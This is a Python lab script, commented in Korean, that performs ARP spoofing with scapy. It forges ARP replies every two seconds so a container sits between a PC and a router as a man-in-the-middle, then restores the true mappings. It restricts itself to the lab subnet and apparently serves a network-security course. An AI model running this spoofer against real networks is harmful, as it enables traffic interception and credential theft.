#!/usr/bin/env python3
"""실습 2-1: ARP 스푸핑으로 내부 PC와 경계 라우터 사이에 끼어든다.

insider 컨테이너 안에서만 실행한다.
    docker compose exec insider python3 /lab/labs/ch02/arp_spoof.py --seconds 30

PC에게는 "라우터(10.20.30.254)의 MAC은 내 MAC"이라고,
라우터에게는 "PC(10.20.30.10)의 MAC은 내 MAC"이라고 2초마다 거짓 ARP 응답을 보낸다.
끝나면 원래 MAC으로 되돌리는 응답을 보내 실습실을 정리한다.
"""
import argparse, ipaddress, time
from scapy.all import ARP, Ether, conf, get_if_hwaddr, getmacbyip, sendp

LAB_NET = ipaddress.ip_network("10.20.30.0/24")

p = argparse.ArgumentParser()
p.add_argument("--victim", default="10.20.30.10")
p.add_argument("--gateway", default="10.20.30.254")
p.add_argument("--seconds", type=int, default=30)
a = p.parse_args()

for ip in (a.victim, a.gateway):
    if ipaddress.ip_address(ip) not in LAB_NET:
        raise SystemExit(f"{ip} 는 실습실 내부망 주소가 아닙니다. 중단합니다.")

iface = conf.iface
me = get_if_hwaddr(iface)
victim_mac, gw_mac = getmacbyip(a.victim), getmacbyip(a.gateway)
print(f"[insider] 내 MAC {me} / PC {victim_mac} / 라우터 {gw_mac}")

def tell(target_ip, target_mac, claim_ip, claim_mac):
    sendp(Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac,
                                      psrc=claim_ip, hwsrc=claim_mac),
          iface=iface, verbose=False)

end = time.time() + a.seconds
try:
    while time.time() < end:
        tell(a.victim, victim_mac, a.gateway, me)
        tell(a.gateway, gw_mac, a.victim, me)
        time.sleep(2)
finally:
    for _ in range(3):
        tell(a.victim, victim_mac, a.gateway, gw_mac)
        tell(a.gateway, gw_mac, a.victim, victim_mac)
    print("[insider] ARP 테이블을 원래대로 되돌렸습니다.")
